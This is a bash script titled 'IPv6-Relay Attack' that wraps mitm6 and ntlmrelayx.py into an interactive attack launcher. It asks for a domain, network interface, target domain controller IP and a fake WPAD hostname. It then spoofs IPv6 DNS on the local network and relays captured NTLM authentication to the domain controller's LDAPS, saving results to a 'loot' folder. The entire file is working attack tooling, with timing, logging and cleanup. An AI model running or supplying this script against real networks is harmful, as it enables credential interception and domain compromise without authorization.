#!/usr/bin/env bash
set -euo pipefail

# Colors
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[0;33m'
BLUE='\033[0;34m'
MAGENTA='\033[0;35m'
CYAN='\033[0;36m'
BOLD='\033[1m'
DIM='\033[2m'
NC='\033[0m'

MAIN_PID=$$

print_banner() {
  cat <<'BANNER'
=*%@@@@@@@@@%##*+                                    .            .*@%##*%****##@%*
+@@@@@@@@@%##**-                              .--++*##**+:         :+*#***#####***%
#%###*##+====-                          ..:--=+*%%@@@@@@@@%:         .-----::-:::::
@@@@@@@@#****:                 :-=++***#%@@@@@@@@@@@@@@@@@@@@        -*###*##%#####
@@@@@%#++===.               .:+*#%%%%%%@@@@@@@@@@@@@@@@@@@@@@@:       -******@%####
@@%%#+==-=-                :=+#%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@=       ******#****+
*++==-::-:                :-+*#%%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@=      .==+*#*#+++=
**++=----.              -+*#%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@=      -+#%%*####*
**+=--==-             -+#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@.      +*%@@@@@@@
:-:.                 :-+##%%%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#      :-++=++===
--:.  .            :=**%%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@=      +**%#**++
-:                .=+*#%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@      =*#**#+*+
:.   .            -=*##%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@+      +##%%#**
                  :===++**###%@@@@@@@@@@@@@@@@@@@%%%%%%%#*=:    .-=*-      .====++*
                  -==++*##%@@@@@@@@@@%##%###%%##*##*+=:         .-=*+      .=++=---
:.:-.            :=+*##@@@@@@%*=-:        .=+**##%%#+-.     .:=+*@@@@.      +**####
....              -=+##%%%+:                .--++%%#+-:        -*@@@@:      .=+++++
....              -=+*=-:         .          .-+%@@@%-         +*=::=.       -=++++
:::               -+++-.  .-===-::            =%@@@@@*         =%@@#*.       .-++++
==-              :=**====++=-:.    :=:      .=#@@@@@@@@-. .:-+#@@@@@@%       -=####
--               .==+=====         -@@.    .-+%@@@@@@@@%-    :-=+%@@@@=      .:****
::                :-===-.    ..    ---:    :+#@@@@@@@@@@@+:    .-*%@@@@:       .---
+.               :=++**+==+##%##*=-::.   :+#@@@@@@@@@@@@@@@@%%%@@@@@@@@@       :=+*
=               .-+*##@@%%#*+===-.     :+#@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@+       =**
-               .=+*##%%%%##+=-:....-=#%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@%       =**
.                -==+**#%@%%##*****#%%@@@@@%%%@@@@@@@@@@@@@@@@@@@@@@@@@@%       .-=
                :=*##%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@**++*#@@@@@@@@@@@@@@%       :=+
                .=*#%%@@@@@@@@@@@@@@@@@@@@@@@@@%*=:     .-+%@@@@@@@@@@@@#        ++
                 :==+**#%@@@@@@@@@@@@@@@@@@@@%*-        :*@@@@@@@@@@@@@@*        -=
                 .==+++**%%@@@@@@@@@@@@@@@@@@@@%*+==+===*%@@@@@@@@@@@@@@*        :+
                 .==+=+++**%%@@@@@@@@@@@@@@@@@@@@@%%%@@@@@@@@@@@@@@@@@@@*        .=
                 :+###*#####%%@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@#        .+
                 .-=++==++=--==++++**%@@@@@@@@@@@#=:           .+#@@@@@%=         -
                  =**#****++====++***#%%#**=:.            -+*#%%@@@@@@@@-         -
                  =*#%%##***++++++*##%@%#*+=========**+++++#@@@@@@@@@@@@-         =
                  -*##%%%##**+++++*#%%%#++**###******+=--:-+*%@@@@@@@@@#          =
                  .=*#%%%%##***********+++*#####*+++-::::.:-*%@@@@@@@@%:          =
                   .-=*+**+++====+++===+=+*+++===---:....:--*#%@@@@@@%-          .-
                     =%%@@%%%%%%%%%%%%%%@@@%%#******####%%@@@@@@@@@@@%         .+#%
                       =*#####**********###**+******##%%@@@@@@@@@@@@%        ::---=
                         -++++************###%%%@@@@@@@@@@@@@@@@@@@%.     :.::::::-
                            ..-====++++***#%%@@@@@@@@@@@@@@@@@@@@@%.     .-%+::....
      :.                        .--=++**#%%@@@@@@@@@@@@@@@@@@@@@@@=     .:::=@-....
.     .:.                           :-=++*%%@@@@@@%%%##**+++=*%@@=    .---====%@=+=

██   ██  █████   ██████ ██   ██ ███████ ██████  ███    ███  █████  ███    ██ 
██   ██ ██   ██ ██      ██  ██  ██      ██   ██ ████  ████ ██   ██ ████   ██ 
███████ ███████ ██      █████   █████   ██████  ██ ████ ██ ███████ ██ ██  ██ 
██   ██ ██   ██ ██      ██  ██  ██      ██   ██ ██  ██  ██ ██   ██ ██  ██ ██ 
██   ██ ██   ██  ██████ ██   ██ ███████ ██   ██ ██      ██ ██   ██ ██   ████ 

  ██████  ██▓    ▄▄▄      ▄▄▄       ▄████▄   ▄▄▄     ▄▄▄█████▓▄▄▄█████▓ ▄▄▄       ▄████▄   ██ ▄█▀
▒██    ▒ ▓██▒   ▒████▄   ▒████▄    ▒██▀ ▀█   ▒████▄   ▓  ██▒ ▓▒▓  ██▒ ▓▒▒████▄    ▒██▀ ▀█   ██▄█▒ 
░ ▓██▄   ▒██░   ▒██  ▀█▄ ▒██  ▀█▄  ▒▓█    ▄  ▒██  ▀█▄ ▒ ▓██░ ▒░▒ ▓██░ ▒░▒██  ▀█▄  ▒▓█    ▄ ▓███▄░ 
  ▒   ██▒▒██░   ░██▄▄▄▄██░██▄▄▄▄██ ▒▓▓▄ ▄██▒ ░██▄▄▄▄██░ ▓██▓ ░ ░ ▓██▓ ░ ░██▄▄▄▄██ ▒▓▓▄ ▄██▒▓██ █▄ 
▒██████▒▒░██████▒▓█   ▓██▒▓█   ▓██▒▒ ▓███▀ ░ ▓█   ▓██▒ ▒██▒ ░   ▒██▒ ░  ▓█   ▓██▒▒ ▓███▀ ░▒██▒ █▄
▒ ▒▓▒ ▒ ░░ ▒░▓  ░▒▒   ▓▒█░▒▒   ▓▒█░░ ░▒ ▒  ░ ▒▒   ▓▒█░ ▒ ░░     ▒ ░░    ▒▒   ▓▒█░░ ░▒ ▒  ░▒ ▒▒ ▓▒
░ ░▒  ░ ░░ ░ ▒  ░ ▒   ▒▒ ░ ▒   ▒▒ ░  ░  ▒     ▒   ▒▒ ░   ░        ░      ▒   ▒▒ ░  ░  ▒   ░ ░▒ ▒░
░  ░  ░    ░ ░    ░   ▒    ░   ▒   ░          ░   ▒    ░        ░        ░   ▒   ░        ░ ░░ ░ 
      ░      ░  ░     ░  ░     ░  ░░ ░            ░  ░                       ░  ░░ ░      ░  ░   
                                   ░                                             ░               
IPv6-Relay Attack
by Doorman                                                                                               

BANNER
}

say() { printf "%b\n" "$*"; }

require_cmd() {
  if ! command -v "$1" >/dev/null 2>&1; then
    say "${RED}Missing dependency:${NC} $1"
    return 1
  fi
}

prompt() {
  local var_name="$1"
  local prompt_text="$2"
  local default_value="${3:-}"
  local input
  if [[ -n "$default_value" ]]; then
    read -r -p "$prompt_text [$default_value]: " input
    input="${input:-$default_value}"
  else
    read -r -p "$prompt_text: " input
  fi
  printf -v "$var_name" '%s' "$input"
}

print_banner
say "${DIM}Playful mode engaged. Please fill in the details.${NC}"

prompt DOMAIN "Domain name" "example.local"
prompt IFACE "Interface (e.g. eth0)" "eth0"
prompt TARGET_IP "Target DC IP for LDAPS" "192.0.2.10"
prompt WH_HOST "WPAD hostname" "fakepad.${DOMAIN}"
prompt OUT_DIR "Output folder" "./loot"

VERBOSE="no"
read -r -p "Verbose output? (y/N): " v
if [[ "${v,,}" == "y" || "${v,,}" == "yes" ]]; then
  VERBOSE="yes"
fi

mkdir -p "$OUT_DIR"

require_cmd mitm6 || exit 1
require_cmd ntlmrelayx.py || exit 1

say "${GREEN}Starting tools...${NC}"

MITM_CMD=(mitm6 -d "$DOMAIN" -i "$IFACE")
RELAY_CMD=(ntlmrelayx.py -6 -t "ldaps://${TARGET_IP}" -wh "$WH_HOST" -l "$OUT_DIR")

MITM_LOG="$OUT_DIR/mitm6.log"
RELAY_LOG="$OUT_DIR/ntlmrelayx.log"

confirm_stop() {
  local prompt_text="$1"
  local ans
  # Never block in background monitors.
  if [[ "$BASHPID" != "$MAIN_PID" ]]; then
    return 0
  fi
  if [[ ! -t 0 && ! -r /dev/tty ]]; then
    return 0
  fi
  if ! read -r -t 15 -p "$prompt_text (Y/n): " ans < /dev/tty; then
    return 0
  fi
  if [[ -z "$ans" || "${ans,,}" == "y" || "${ans,,}" == "yes" ]]; then
    return 0
  fi
  return 1
}

monitor_tools() {
  local mitm_err_notified=0
  local relay_err_notified=0
  while true; do
    sleep 5
    if ! kill -0 "$MITM_PGID" 2>/dev/null; then
      say "${RED}mitm6 stopped unexpectedly.${NC}"
      if confirm_stop "Stop all tools?"; then
        kill -TERM "$MAIN_PID" 2>/dev/null || true
      fi
      return
    fi
    if ! kill -0 "$RELAY_PGID" 2>/dev/null; then
      say "${RED}ntlmrelayx stopped unexpectedly.${NC}"
      if confirm_stop "Stop all tools?"; then
        kill -TERM "$MAIN_PID" 2>/dev/null || true
      fi
      return
    fi

    if [[ "$VERBOSE" != "yes" ]]; then
      if [[ -f "$MITM_LOG" ]] && grep -qiE 'error|fail|exception|traceback' "$MITM_LOG"; then
        if [[ $mitm_err_notified -eq 0 ]]; then
          mitm_err_notified=1
          say "${YELLOW}mitm6 log shows errors. Check $MITM_LOG.${NC}"
          if confirm_stop "Stop all tools?"; then
            kill -TERM "$MAIN_PID" 2>/dev/null || true
          fi
        fi
      fi
      if [[ -f "$RELAY_LOG" ]] && grep -qiE 'error|fail|exception|traceback' "$RELAY_LOG"; then
        if [[ $relay_err_notified -eq 0 ]]; then
          relay_err_notified=1
          say "${YELLOW}ntlmrelayx log shows errors. Check $RELAY_LOG.${NC}"
          if confirm_stop "Stop all tools?"; then
            kill -TERM "$MAIN_PID" 2>/dev/null || true
          fi
        fi
      fi
    fi
  done
}

run_timer() {
  # Total runtime: 5 minutes, warn at 2 minutes left
  sleep 180
  say "${YELLOW}2 minutes left...${NC}"
  sleep 120
  say "${YELLOW}Time limit reached. Stopping tools.${NC}"
  cleanup
  exit 0
}

cleanup() {
  say "${YELLOW}\nStopping tools...${NC}"
  if [[ -n "${MITM_PGID:-}" ]]; then
    kill -- -"$MITM_PGID" 2>/dev/null || true
  fi
  if [[ -n "${RELAY_PGID:-}" ]]; then
    kill -- -"$RELAY_PGID" 2>/dev/null || true
  fi
  if [[ -n "${TIMER_PID:-}" ]]; then
    kill "${TIMER_PID}" 2>/dev/null || true
  fi
  if [[ -n "${MONITOR_PID:-}" ]]; then
    kill "${MONITOR_PID}" 2>/dev/null || true
  fi
  say "${GREEN}Done.${NC}"
}
trap cleanup INT TERM EXIT

set -m

if [[ "$VERBOSE" == "yes" ]]; then
  say "${CYAN}Verbose mode enabled. Streaming both outputs:${NC}"

  ( stdbuf -oL -eL "${MITM_CMD[@]}" 2>&1 | awk -v c="$BLUE" -v nc="$NC" '{print c "[mitm6] " nc $0}' ) &
  MITM_PGID=$!

  ( stdbuf -oL -eL "${RELAY_CMD[@]}" 2>&1 | awk -v c="$MAGENTA" -v nc="$NC" '{print c "[ntlmrelayx] " nc $0}' ) &
  RELAY_PGID=$!
else
  say "${CYAN}Verbose mode off. Logging to:${NC}"
  say "${DIM}  $MITM_LOG${NC}"
  say "${DIM}  $RELAY_LOG${NC}"

  ( "${MITM_CMD[@]}" >"$MITM_LOG" 2>&1 ) &
  MITM_PGID=$!

  ( "${RELAY_CMD[@]}" >"$RELAY_LOG" 2>&1 ) &
  RELAY_PGID=$!

  say "${GREEN}Tools running. Press Ctrl+C to stop.${NC}"
fi

run_timer &
TIMER_PID=$!

monitor_tools &
MONITOR_PID=$!

wait
